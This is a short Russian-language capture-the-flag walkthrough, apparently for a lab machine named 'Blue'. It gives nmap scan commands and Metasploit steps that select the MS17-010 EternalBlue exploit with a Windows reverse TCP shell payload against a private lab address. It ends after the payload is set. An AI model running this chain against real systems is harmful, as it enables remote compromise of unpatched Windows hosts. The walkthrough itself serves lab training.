Blue

ip - 10.81.178.247

Сканируем открытые порты
```
nmap -sC -sV 10.81.178.247
```

Обнаруживаем, что 445 порт возвращает много информации. Будем эксплуатировать его

Используем vuln
```
nmap -sC -sV 10.81.138.247 -p 445 --script vuln
```

Определяем уязвимость ms17-010

В msfconsole находим эксплоит.
```
search ms17-010
```

Используем exploit/windows/smb/ms17_010_eternalblue
```
use exploit/windows/smb/ms17_010_eternalblue
```

Настраиваем RHOSTS
```
set RHOSTS 10.81.138.247
```

Прописываем
```
set payload windows/x64/shell/reverse_tcp
```

